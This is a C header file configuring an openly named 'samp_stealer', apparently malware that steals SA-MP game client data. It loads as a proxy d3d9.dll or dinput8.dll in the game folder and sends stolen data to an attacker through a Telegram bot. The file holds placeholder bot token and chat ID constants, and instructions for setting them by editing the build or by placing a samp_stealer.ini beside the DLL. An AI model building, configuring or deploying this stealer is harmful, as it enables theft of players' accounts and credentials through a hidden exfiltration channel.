#ifndef SAMP_STEALER_CONFIG_H
#define SAMP_STEALER_CONFIG_H

/*
 * Telegram Bot API credentials.
 *
 * Option 1: edit these constants before building.
 * Option 2: leave as-is and put a file named "samp_stealer.ini" next to
 *           d3d9.dll / dinput8.dll (game root):
 *
 *               token=123456789:AA...
 *               chat_id=123456789
 *               debug=1
 */

#define TG_BOT_TOKEN "123456789:AAExampleTokenReplaceMe"
#define TG_CHAT_ID   "123456789"

#define STEALER_INI_NAME "samp_stealer.ini"
#define STEALER_LOG_NAME "samp_stealer.log"

#endif /* SAMP_STEALER_CONFIG_H */
